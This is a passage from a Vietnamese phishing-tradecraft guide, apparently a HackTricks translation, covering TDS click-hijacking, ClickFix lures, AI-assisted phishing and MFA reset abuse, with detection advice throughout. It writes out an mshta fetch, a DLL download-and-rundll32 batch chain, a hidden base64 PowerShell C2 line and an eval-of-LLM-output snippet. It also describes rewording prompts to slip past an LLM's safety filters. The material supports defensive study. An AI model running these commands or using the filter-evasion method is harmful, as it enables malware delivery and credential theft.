* Giám sát các tiến trình con của trình duyệt khi mở trình cài đặt:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Tìm kiếm các LOLBin thường bị trình tải giai đoạn đầu lạm dụng (ví dụ: `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Chiếm quyền nhấp vào nút tải xuống bằng cách chuyển tiếp qua TDS
Một số cổng phần mềm giả mạo giữ cho thuộc tính tải xuống hiển thị `href` trỏ đến URL GitHub/bản phát hành **thật** , nhưng chiếm quyền tương tác **đầu tiên** của người dùng bằng JavaScript và thay vào đó đưa nạn nhân vào một chuỗi **Hệ thống phân phối lưu lượng (TDS)** .<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Đặc điểm chính:
- Hook thường chạy trong **giai đoạn capture** (`true`) trên `document`, nên nó kích hoạt trước các trình xử lý của trang web.
- Chrome thường dùng `mousedown` thay vì `click` để gắn chuyển hướng với một **thao tác hợp lệ của người dùng** và tăng khả năng vượt qua trình chặn cửa sổ bật lên.
- Một số biến thể mở sẵn `about:blank` hoặc tạo các cú nhấp chuột `<a target="_blank">` giả lập, rồi chỉ sau đó mới gán URL TDS.
- Các giới hạn phía trình duyệt thường được lưu trong `localStorage`, vì vậy **lần nhấp đầu tiên** có thể dẫn đến mã độc, còn các lần làm mới/thử lại sẽ quay về liên kết hiển thị trông có vẻ vô hại.
- TDS có thể lọc theo referrer, miền truy cập, GEO, dấu vân tay trình duyệt/thiết bị, kiểm tra VPN/trung tâm dữ liệu, ngữ cảnh nhấp chuột và bộ đếm theo phiên, khiến việc phát lại của nhà phân tích không thể dự đoán.

Ý tưởng cho bên phòng thủ:
- So sánh `href` được **hiển thị** với đích điều hướng **thực tế** được tạo ra khi nhấp.
- Tìm các trình xử lý `document.addEventListener(..., true)` gọi cả `preventDefault()` lẫn `stopImmediatePropagation()` quanh `window.open`, `about:blank` hoặc các cú nhấp vào thẻ neo được giả lập.
- Coi các cụm miền tải phần mềm mới đăng ký cùng tải một giai đoạn CloudFront/JS là dấu hiệu có độ tin cậy cao của mô hình đầu độc SEO/TDS.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix từ các trang xác minh giả mạo + các lệnh gọi LOLBAS trông như tải tệp lưu trữ
Một số nhánh TDS kết thúc ở trang xác minh giả mạo (kiểu Cloudflare/IUAM), yêu cầu nạn nhân chạy một tệp nhị phân Windows đáng tin cậy, chẳng hạn như:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notes:
- `mshta.exe` thực thi **HTA/VBScript ở đầu phản hồi**, ngay cả khi URL giả dạng một tệp lưu trữ `.7z`; dữ liệu lưu trữ được nối thêm có thể chỉ là mồi nhử.
- Các giai đoạn tiếp theo thường tiếp tục đánh lừa về loại tệp (`.rtf` cho PowerShell, `.asar` cho Python, tệp ZIP chứa nhị phân được đệm thêm dữ liệu), rồi chuyển sang **ánh xạ PE thủ công / thực thi trong bộ nhớ**.
- Nếu bạn đang ứng phó với một trong các chuỗi này, hãy bảo toàn **dữ liệu mạng + bộ nhớ từ lần chạy thành công đầu tiên**: các lần phát lại sau đó có thể chỉ cho thấy một đường dẫn trình cài đặt/SFX vô hại hoặc thất bại vì việc phát hành tải trọng/khóa đã được ràng buộc với phiên TDS ban đầu.

### <span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>Kỹ thuật phát tán DLL qua ClickFix (bản cập nhật CERT giả mạo)
* Mồi nhử: bản sao thông báo tư vấn của CERT quốc gia có nút **Cập nhật** hiển thị hướng dẫn “khắc phục” từng bước. Nạn nhân được chỉ dẫn chạy một tệp batch tải DLL xuống rồi thực thi bằng `rundll32`.<sup>[[12]](#references)</sup>
* Chuỗi batch thường gặp được ghi nhận:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` ghi tải trọng vào `%TEMP%`, một khoảng chờ ngắn che giấu độ trễ mạng, sau đó `rundll32` gọi điểm vào được xuất (`notepad`).
* DLL gửi thông tin nhận dạng máy chủ và thăm dò C2 vài phút một lần. Các lệnh từ xa được gửi dưới dạng **PowerShell mã hóa base64** , thực thi ẩn và bỏ qua chính sách:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Cách này duy trì tính linh hoạt của C2 (máy chủ có thể thay đổi tác vụ mà không cần cập nhật DLL) và ẩn các cửa sổ dòng lệnh. Hãy tìm các tiến trình PowerShell con của `rundll32.exe` cùng sử dụng `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression`.
* Bên phòng thủ có thể tìm các lệnh gọi lại HTTP(S) theo mẫu `...page.php?tynor=<COMPUTER>sss<USER>` và chu kỳ thăm dò 5 phút sau khi DLL được tải.

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Phát tán quảng cáo độc hại qua RTB được kích hoạt khi hiển thị

Khác với kết quả tìm kiếm được tài trợ cần người dùng nhấp vào, quảng cáo RTB có thể tải JavaScript của bên thứ ba khi nội dung quảng cáo được hiển thị trên trang web hoặc ứng dụng. Citizen Lab ghi nhận các thẻ quảng cáo gọi một máy chủ quyết định riêng biệt cùng với các mã định danh quảng cáo. Hầu hết lượt hiển thị quảng cáo nhận được phản hồi trống; một số lượt được chọn có thể nhận JavaScript. Vì vậy, phản hồi lành tính khi phát lại không chứng minh rằng mọi người xem đều nhận được cùng một nội dung.<sup>[[14]](#references)</sup>

Đây là một **cơ chế phân phối**, chứ bản thân nó không phải là một vụ khai thác: việc thực thi JavaScript trong ngữ cảnh hiển thị quảng cáo không tự động cài đặt phần mềm gián điệp. Không có thông tin tiết lộ về lỗ hổng khai thác của trình duyệt hoặc hệ điều hành, vì vậy chỉ riêng một lượt hiển thị quảng cáo hoặc yêu cầu gửi đến máy chủ quyết định không phải là bằng chứng đã bị lây nhiễm. Để biết về khía cạnh liên kết định danh trong nhắm mục tiêu RTB, xem [Mô hình hóa mối đe dọa và tách biệt danh tính](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>Chiến dịch lừa đảo qua mạng được tăng cường bằng AI
Kẻ tấn công hiện kết hợp **LLM và API nhân bản giọng nói** để tạo mồi nhử được cá nhân hóa hoàn toàn và tương tác theo thời gian thực.

| Lớp | Ví dụ về cách tác nhân đe dọa sử dụng |
|-------|-----------------------------|
|Tự động hóa|Tạo và gửi hơn 100 nghìn email/SMS với câu chữ được ngẫu nhiên hóa và liên kết theo dõi.|
|AI tạo sinh|Tạo email *dành riêng cho từng người* , đề cập đến các thương vụ M&A công khai, những câu đùa nội bộ trên mạng xã hội; giả giọng CEO bằng deepfake trong trò lừa đảo gọi lại.|
|AI tác nhân|Tự động đăng ký tên miền, thu thập thông tin tình báo nguồn mở, soạn email ở giai đoạn tiếp theo khi nạn nhân nhấp vào nhưng không gửi thông tin đăng nhập.|

**Biện pháp phòng thủ:**  
• Thêm **biểu ngữ động** làm nổi bật các thư được gửi từ hệ thống tự động không đáng tin cậy (dựa trên bất thường ARC/DKIM).  
• Triển khai **cụm từ xác minh sinh trắc học giọng nói** cho các yêu cầu qua điện thoại có rủi ro cao.  
• Liên tục mô phỏng các mồi nhử do AI tạo ra trong chương trình nâng cao nhận thức – các mẫu tĩnh đã lỗi thời.

Xem thêm – lạm dụng trình duyệt tự hành để lừa đảo đánh cắp thông tin đăng nhập:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Xem thêm – lạm dụng công cụ CLI cục bộ và MCP của tác nhân AI (để kiểm kê bí mật và phát hiện):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>Lắp ghép JavaScript lừa đảo trong lúc chạy với sự hỗ trợ của LLM (tạo mã ngay trong trình duyệt)

Kẻ tấn công có thể phát tán HTML trông vô hại và **tạo mã đánh cắp dữ liệu ngay khi chạy** bằng cách yêu cầu một **API LLM đáng tin cậy** viết JavaScript, rồi thực thi mã đó trong trình duyệt (ví dụ: `eval` hoặc `<script>` động).<sup>[[8]](#references)</sup>

1. **Dùng lời nhắc để che giấu:** mã hóa URL rò rỉ dữ liệu/các chuỗi Base64 trong lời nhắc; lặp lại và điều chỉnh câu chữ để vượt qua bộ lọc an toàn và giảm hiện tượng bịa đặt.
2. **Gọi API phía máy khách:** khi tải trang, JS gọi một LLM công khai (Gemini/DeepSeek, v.v.) hoặc proxy CDN; trong HTML tĩnh chỉ có lời nhắc/lệnh gọi API.
3. **Lắp ghép và thực thi:** nối phản hồi rồi thực thi nó (đa hình theo từng lượt truy cập):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Lừa đảo/đánh cắp dữ liệu:** mã được tạo ra cá nhân hóa mồi nhử (ví dụ: phân tích cú pháp token LogoKit) và gửi thông tin đăng nhập đến điểm cuối được ẩn trong prompt.

**Đặc điểm né tránh**
- Lưu lượng truy cập đi đến các miền LLM nổi tiếng hoặc proxy CDN uy tín; đôi khi thông qua WebSocket đến một máy chủ phụ trợ.
- Không có tải trọng tĩnh; JavaScript độc hại chỉ tồn tại sau khi kết xuất.
- Các lần tạo không xác định tạo ra trình đánh cắp dữ liệu **độc nhất** cho mỗi phiên.

**Ý tưởng phát hiện**
- Chạy môi trường sandbox có bật JavaScript; gắn cờ **`eval` khi chạy/thao tác tạo script động bắt nguồn từ phản hồi LLM**.
- Tìm các yêu cầu POST từ giao diện người dùng đến API LLM ngay sau đó là `eval`/`Function` trên văn bản trả về.
- Cảnh báo khi phát hiện miền LLM chưa được phê duyệt trong lưu lượng máy khách, cùng với các yêu cầu POST thông tin xác thực tiếp theo.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>Biến thể làm người dùng kiệt sức vì MFA / dội thông báo đẩy – Buộc đặt lại
Ngoài kiểu dội thông báo đẩy truyền thống, kẻ tấn công chỉ cần **buộc đăng ký MFA mới** trong cuộc gọi với bộ phận hỗ trợ, vô hiệu hóa token hiện có của người dùng. Mọi yêu cầu đăng nhập tiếp theo đều có vẻ hợp pháp đối với nạn nhân.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Theo dõi các sự kiện AzureAD/AWS/Okta trong đó **`deleteMFA` + `addMFA`** xảy ra **trong vòng vài phút từ cùng một IP**.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Chiếm quyền clipboard / Pastejacking

Kẻ tấn công có thể âm thầm sao chép các lệnh độc hại vào clipboard của nạn nhân từ một trang web bị xâm phạm hoặc giả mạo tên miền, rồi lừa người dùng dán chúng vào **Win + R**, **Win + X** hoặc cửa sổ terminal, thực thi mã tùy ý mà không cần tải xuống hay tệp đính kèm.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Lừa đảo qua thiết bị di động & phát tán ứng dụng độc hại (Android & iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>Chiếm quyền liên kết thiết bị WhatsApp bằng thủ đoạn lừa đảo xã hội qua mã QR
* Một trang mồi nhử (ví dụ: “kênh” giả mạo của bộ/ngành hoặc CERT) hiển thị mã QR WhatsApp Web/Desktop và hướng dẫn nạn nhân quét mã, âm thầm thêm kẻ tấn công làm **thiết bị được liên kết**.<sup>[[12]](#references)</sup>
* Kẻ tấn công ngay lập tức có thể xem cuộc trò chuyện/danh bạ cho đến khi phiên bị gỡ bỏ. Sau đó, nạn nhân có thể thấy thông báo “thiết bị mới được liên kết”; đội phòng thủ có thể tìm các sự kiện liên kết thiết bị bất thường xảy ra ngay sau khi truy cập các trang QR không đáng tin cậy.

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Lừa đảo chỉ nhắm đến thiết bị di động để né trình thu thập dữ liệu/môi trường sandbox
Kẻ tấn công ngày càng thường giới hạn luồng lừa đảo bằng một bước kiểm tra thiết bị đơn giản để trình thu thập dữ liệu trên máy tính không bao giờ đến được các trang cuối cùng. Một kiểu phổ biến là dùng một tập lệnh nhỏ để kiểm tra DOM có hỗ trợ cảm ứng hay không rồi gửi kết quả đến điểm cuối máy chủ; các máy khách không phải thiết bị di động nhận HTTP 500 (hoặc trang trống), còn người dùng di động được hiển thị toàn bộ quy trình.<sup>[[7]](#references)</sup>

Đoạn mã máy khách tối giản (logic điển hình):

```html
<script src="/static/detect_device.js"></script>
```

Logic của `detect_device.js` (đơn giản hóa):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Hành vi máy chủ thường được ghi nhận:
- Thiết lập cookie phiên trong lần tải đầu tiên.
- Chấp nhận `POST /detect {"is_mobile":true|false}`.
- Trả về 500 (hoặc nội dung giữ chỗ) cho các yêu cầu GET tiếp theo khi `is_mobile=false`; chỉ phân phát nội dung lừa đảo nếu giá trị là `true`.

Heuristic săn tìm và phát hiện:
- Truy vấn urlscan: `filename:"detect_device.js" AND page.status:500`
- Dữ liệu đo từ xa trên web: chuỗi `GET /static/detect_device.js` → `POST /detect` → HTTP 500 đối với thiết bị không phải di động; các đường dẫn của nạn nhân dùng thiết bị di động hợp lệ trả về 200 kèm HTML/JS tiếp theo.
- Chặn hoặc kiểm tra kỹ các trang chỉ hiển thị nội dung dựa trên `ontouchstart` hoặc các phép kiểm tra thiết bị tương tự.

Mẹo phòng thủ:
- Chạy trình thu thập dữ liệu với dấu vân tay giống thiết bị di động và bật JS để phát hiện nội dung bị ẩn.
- Cảnh báo về các phản hồi 500 đáng ngờ xuất hiện sau `POST /detect` trên các tên miền mới đăng ký.

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>Kiểm tra camera bị kiểm soát bởi máy chủ trong các buổi phỏng vấn giả

Cổng phỏng vấn giả có thể viện cớ camera bị lỗi để yêu cầu cài đặt một trình điều khiển giả mạo. Trong một cổng, nút Bắt đầu đọc `driverStatus` do máy chủ cung cấp cho tài khoản **trước khi** gọi `navigator.mediaDevices.getUserMedia()`. Khi trạng thái bằng không, cổng bỏ qua yêu cầu truy cập camera, hiển thị trạng thái đang kiểm tra trong sáu giây rồi báo lỗi tương thích. Yêu cầu truy cập camera thực sự chỉ dành cho các tài khoản được đánh dấu là đã cài đặt trình điều khiển. Video là tùy chọn, nên lỗi này chỉ là cái cớ dụ dỗ chứ không phải yêu cầu kỹ thuật bắt buộc.<sup>[[15]](#references)</sup>

Thông báo lỗi hướng ứng viên đến một trang “cấu hình VS Code được đề xuất”. Trang đó chọn bản tải xuống phù hợp với nền tảng dựa trên user agent của trình duyệt và hướng dẫn ứng viên chạy tệp đó trên máy; trình cài đặt đã tải xuống sẽ tải về và chạy một bộ nạp Node. Chỉ mở trang camera không khiến mã thực thi. Quy trình tuyển dụng tương tự cũng cung cấp một dự án làm tại nhà với một [tác nhân kích hoạt plugin Tailwind trong quá trình build](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Tạo biến thể tên miền được dùng trong các cuộc tấn công lừa đảo (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Phát hiện lừa đảo: Công cụ và kỹ thuật (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Đánh cắp thông tin đăng nhập và vượt qua 2FA bằng noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Đánh cắp phiên và vượt qua 2FA bằng EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Cách cài đặt và cấu hình DKIM với Postfix trên Debian Wheezy (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [Báo cáo ứng phó sự cố toàn cầu Unit 42 năm 2025 – Phiên bản kỹ nghệ xã hội](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Smishing âm thầm – cơ sở hạ tầng lừa đảo chỉ nhắm đến thiết bị di động và heuristic phát hiện (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Biên giới tiếp theo của các cuộc tấn công lắp ráp trong thời gian chạy: Tận dụng LLM để tạo JavaScript lừa đảo theo thời gian thực](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Mạo danh, chiếm quyền nhấp chuột và TDS: Bên trong hệ sinh thái phát tán phần mềm độc hại](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Chiếm dụng bit Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Chiếm quyền lưu lượng truy cập đến windows.com của Microsoft bằng cách lật bit (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Tình yêu? Thật ra là: Ứng dụng hẹn hò giả được dùng làm mồi nhử trong chiến dịch phần mềm gián điệp có chủ đích tại Pakistan](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [IoC và mẫu GhostChat của ESET](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [Vạch trần AdFection: Cách Discover-Tech biến quảng cáo nhắm mục tiêu thành đường dây phát tán phần mềm gián điệp đánh thuê không cần nhấp chuột](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [Nghiên cứu bảo mật JFrog - Phỏng vấn lây nhiễm - Chỉ cách một cuộc phỏng vấn là bị nhiễm](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research - Không phải tất cả những gì lấp lánh đều là vàng](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
